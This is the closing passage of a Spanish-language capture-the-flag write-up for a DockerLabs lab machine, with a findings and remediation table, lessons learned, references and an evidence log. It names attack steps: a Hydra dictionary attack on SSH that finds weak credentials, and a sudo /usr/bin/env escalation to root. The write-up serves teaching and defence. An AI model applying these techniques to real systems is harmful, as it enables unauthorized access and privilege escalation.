| 3 | **SSH con autenticación por contraseña y sin límite de intentos** | Hydra prueba 100 combinaciones sin bloqueo ni retardo | Ataque de diccionario online exitoso | [CWE-307](https://cwe.mitre.org/data/definitions/307.html) | Deshabilitar `PasswordAuthentication`, usar solo claves SSH, limitar usuarios permitidos con `AllowUsers`, aplicar `fail2ban`/límite de conexiones y monitorizar intentos fallidos |
| 4 | **Regla `sudo` insegura: `(ALL) NOPASSWD: /usr/bin/env`** | `sudo -l` la muestra y `sudo /usr/bin/env /bin/bash` da root | Escalada de privilegios local de `legacy` a `root` | [CWE-250](https://cwe.mitre.org/data/definitions/250.html), [CWE-269](https://cwe.mitre.org/data/definitions/269.html) | Eliminar la regla; no conceder `NOPASSWD` a utilidades que ejecutan comandos; mínimo privilegio; wrappers con argumentos fijos; auditar `sudoers` con GTFOBins como referencia |
| 5 | **Reto en Bash que asocia la respuesta «hacker» con root** (`.reto_cyber.sh`) | Script oculto en el home de `legacy`; según la sesión, responde «no eres root» con `cracker` y asocia root con `hacker` | Si el script eleva privilegios de forma real, es una puerta trasera educativa; si solo simula, distrae y normaliza malas prácticas | [CWE-269](https://cwe.mitre.org/data/definitions/269.html) | No condicionar privilegios a preguntas triviales; eliminar la lógica de elevación; usar permisos y controles reales; documentar los retos sin afectar la seguridad del sistema |
| 6 | **Información sensible en archivos ocultos y metadatos de compilación** | `.desconectate.txt`, `.reto_cyber.sh`, `/tmp/legacy.cbl`, `REDJOHN-LOGIN` en `strings` | Facilita la comprensión del entorno y la narrativa; no es un vector directo pero ayuda al atacante | [CWE-538](https://cwe.mitre.org/data/definitions/538.html) | Minimizar archivos y metadatos innecesarios en producción; compilar sin rutas de depuración (`-fdebug-prefix-map`, `strip`); no dejar notas internas en el home |
| 7 | **Aplicación ejecutada en contenedor Docker sin endurecimiento específico** | Hostname de contenedor (`d4bbacd1683b`) y kernel del host visibles | El contenedor no es una frontera de seguridad; un root en el contenedor puede afectar al host si hay montajes o el socket de Docker accesibles | — | Ejecutar como usuario no root, `read_only` cuando sea posible, sin `--privileged`, sin montar el socket de Docker, límites de recursos y aislamiento de red; no almacenar secretos en la imagen |

> **Nota sobre las evidencias:** las credenciales y la flag mostradas pertenecen exclusivamente a este laboratorio público de DockerLabs. En un informe profesional real, las flags, contraseñas y tokens se redactarían o marcarían como confidenciales. Aquí se incluyen con fines didácticos porque son parte del reto y ya aparecen en las capturas.

---

## 9. Lecciones aprendidas

1. **La enumeración web no termina en la portada.** La página no tenía formulario ni enlaces visibles, pero `gobuster` encontró un binario descargable que contenía la primera credencial y la flag. La pista «todos los archivos están ocultos» era literal.
2. **Un resultado negativo es un resultado.** ExifTool no encontró nada en la imagen. Eso no significa que la máquina no tenga solución: significa que la hipótesis de esteganografía en metadatos no era el camino.
3. **Las credenciales de un componente no siempre sirven en otro.** `hacker:hacker` funcionaba en el binario, pero no en SSH. El valor estaba en el **patrón** (`usuario = contraseña`), no en la credencial literal.
4. **Los diccionarios dirigidos son potentes.** Un listado de 10 nombres basado en el contexto de *Tron* fue suficiente para encontrar dos credenciales válidas. El contexto de la máquina (temática, nombres visibles, palabra «hacker», «legacy», «flynn») guía el ataque.
5. **`strings` es una herramienta de primera línea en análisis de binarios.** Sin descompilar, permitió identificar GnuCOBOL (`cob_*`, `libcob.so`), el fuente original (`/tmp/legacy.cbl`), el `PROGRAM-ID` (`REDJOHN-LOGIN`), la credencial `hacker` y la flag.
6. **La dependencia también es una pista.** Que el binario pidiera `libcob` llevó a instalar `libcob4t64` y a entender que era un programa COBOL compilado con GnuCOBOL. Conocer la tecnología ayuda a explicar el comportamiento y a documentarlo.
7. **`sudo -l` debe ser uno de los primeros comandos tras obtener una shell.** Encontrar `(ALL) NOPASSWD: /usr/bin/env` convirtió una shell de usuario en root en un solo paso. GTFOBins es la referencia para reconocer estos abusos.
8. **Leer antes de ejecutar.** Los archivos ocultos `.desconectate.txt` y `.reto_cyber.sh` forman parte de la narrativa; revisar su contenido evita ejecutar código desconocido a ciegas y ayuda a entender el diseño del reto.
9. **Documentar evidencias desde el inicio.** Guardar las salidas de Nmap (`target`, `objet`), la enumeración (`scan_file.txt`), el diccionario (`tron.txt`) y la salida de Hydra (`exploit`) permitió reconstruir el ataque y redactar este writeup con comandos y resultados verificables.

---

## 10. Referencias

- **DockerLabs** — plataforma oficial: <https://dockerlabs.es>
- **Autoría de DockerLabs** (Mario Álvarez Fernández, «El Pingüino de Mario»): <https://dockerlabs.es/autoria>
- **Descarga de Legacybughunter**: <https://dockerlabs.es/maquinas/363/descargar>
- **Nmap Reference Guide**: <https://nmap.org/book/man.html>
- **Gobuster**: <https://github.com/OJ/gobuster>
- **ExifTool**: <https://exiftool.org/>
- **GnuCOBOL**: <https://gnucobol.sourceforge.io/>
- **Hydra**: <https://github.com/vanhauser-thc/thc-hydra>
- **GTFOBins — env**: <https://gtfobins.github.io/gtfobins/env/>
- **MITRE CWE**: <https://cwe.mitre.org/>

---

## 11. Evidencias de la sesión

Todas las capturas están en [`05-evidence/`](05-evidence/) y se referencian a lo largo del writeup.

| # | Captura | Fase | Qué muestra |
| :---: | :--- | :--- | :--- |
| 01 | [`01-despliegue-dockerlabs.png`](05-evidence/01-despliegue-dockerlabs.png) | Despliegue | `auto_deploy.sh` levanta la máquina y asigna `172.17.0.2` |
| 02 | [`02-estructura-de-trabajo.png`](05-evidence/02-estructura-de-trabajo.png) | Organización | Directorio del laboratorio con `scan`, `content`, `exploit` y archivos del reto |
| 03 | [`03-nmap-target.png`](05-evidence/03-nmap-target.png) | Reconocimiento | Nmap `-p- --open --min-rate 5000 -sS -n -Pn`: 22 y 80 abiertos |
| 04 | [`04-nmap-objet.png`](05-evidence/04-nmap-objet.png) | Reconocimiento | Nmap `-sCV`: OpenSSH 8.9p1 y Apache 2.4.52 |
| 05 | [`05-gobuster.png`](05-evidence/05-gobuster.png) | Enumeración web | Gobuster descubre `/legacy` (200, 78 192 B) y rutas 403 |
| 06 | [`06-web-legacy.png`](05-evidence/06-web-legacy.png) | Enumeración web | Portada «LEGACY» con estética de *Tron* y la frase de los archivos ocultos |
| 07 | [`07-exiftool.png`](05-evidence/07-exiftool.png) | Enumeración web | Metadatos PNG con ExifTool; sin hallazgos útiles |
| 08 | [`08-instalacion-libcob.png`](05-evidence/08-instalacion-libcob.png) | Análisis del binario | Instalación de `libcob4t64` con `apt` |
| 09 | [`09-ejecucion-legacy.png`](05-evidence/09-ejecucion-legacy.png) | Explotación web | `./legacy` con `hacker:hacker` muestra la flag; con `legacy:legacy` deniega |
| 10 | [`10-strings-legacy.png`](05-evidence/10-strings-legacy.png) | Análisis del binario | `strings` revela símbolos `cob_*`, `libcob`, `/tmp/legacy.cbl`, `REDJOHN-LOGIN`, `hacker` y la flag |
| 11 | [`11-wordlist-tron.png`](05-evidence/11-wordlist-tron.png) | Preparación del ataque | Diccionario `tron.txt` con nombres de *Tron* y términos del reto |
| 12 | [`12-hydra-ssh.png`](05-evidence/12-hydra-ssh.png) | Explotación SSH | Hydra encuentra `legacy:legacy` y `flynn:flynn` |
| 13 | [`13-ssh-legacy.png`](05-evidence/13-ssh-legacy.png) | Acceso inicial | Sesión SSH como `legacy` en el contenedor `d4bbacd1683b` |
| 14 | [`14-enumeracion-local-sudo-l.png`](05-evidence/14-enumeracion-local-sudo-l.png) | Post-explotación | `whoami`, `ls -la` con archivos ocultos y `sudo -l` con `NOPASSWD: /usr/bin/env` |
| 15 | [`15-escalada-root.png`](05-evidence/15-escalada-root.png) | Escalada de privilegios | `sudo /usr/bin/env /bin/bash` da root; `/home` contiene `flynn`, `legacy` y `tron` |
